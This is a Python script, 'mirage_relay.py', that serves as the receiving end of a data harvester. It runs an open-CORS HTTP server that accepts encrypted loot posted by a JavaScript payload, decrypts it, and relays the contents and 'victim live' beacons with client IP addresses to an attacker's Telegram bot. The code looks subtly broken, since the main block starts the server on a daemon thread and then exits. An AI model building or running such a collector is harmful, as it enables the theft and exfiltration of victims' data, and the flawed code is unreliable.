# mirage_relay.py — the collector that catches the harvester's payload
import base64, json, threading, urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from cryptography.fernet import Fernet

KEY = Fernet.generate_key()          # handed to the JS payload at page-serve time
FERNET = Fernet(KEY)
BOT_TOKEN = "PUT_YOUR_BOT_TOKEN"
CHAT_ID   = "PUT_YOUR_CHAT_ID"

def alert(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text}).encode()
    urllib.request.urlopen(url, data=data, timeout=10).close()

class Collector(BaseHTTPRequestHandler):
    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Content-Type", "text/plain")
    def do_OPTIONS(self):
        self.send_response(204); self._cors(); self.end_headers()
    def do_GET(self):
        if "/ping" in self.path:                      # the DNS/preconnect "live" beacon
            alert("Mirage: victim live (ping) — " + self.client_address[0])
        self.send_response(200); self._cors(); self.end_headers(); self.wfile.write(b"ok")
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        blob = self.rfile.read(n)
        try:
            clear = FERNET.decrypt(base64.b64decode(blob)).decode()
            alert("Mirage hit from " + self.client_address[0] + "\n" + clear[:900])
        except Exception:
            alert("Mirage hit (raw) " + self.client_address[0] + " :: " + blob[:400].decode(errors="ignore"))
        self.send_response(200); self._cors(); self.end_headers(); self.wfile.write(b"ok")

def serve():
    HTTPServer(("0.0.0.0", 8080), Collector).serve_forever()

if __name__ == "__main__":
    threading.Thread(target=serve, daemon=True).start()